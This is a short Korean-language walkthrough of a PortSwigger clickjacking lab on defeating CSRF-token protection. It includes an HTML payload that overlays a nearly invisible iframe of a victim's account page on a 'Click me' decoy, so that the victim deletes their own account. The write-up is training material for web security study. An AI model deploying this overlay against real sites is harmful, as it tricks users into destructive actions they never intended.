# CSRF 토큰으로 보호된 기본 클릭재킹

- 원문: [Lab](https://portswigger.net/web-security/clickjacking/lab-basic-csrf-protected)
- 난이도: 🟢 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

CSRF 토큰으로 보호된 계정 삭제를, 클릭재킹으로 피해자가 누르게 한다.

## 풀이

대상을 투명 iframe으로 겹치고, 삭제 버튼 위에 유인 텍스트를 배치.

```
<style>iframe{opacity:0.0001;position:absolute;z-index:2}#d{position:absolute;z-index:1}</style>
<div id="d" style="top:...px;left:...px">Click me</div>
<iframe src="https://VICTIM/my-account"></iframe>
```

## 포인트

- 클릭은 피해자의 정상 세션에서 일어나므로 CSRF 토큰이 무력.
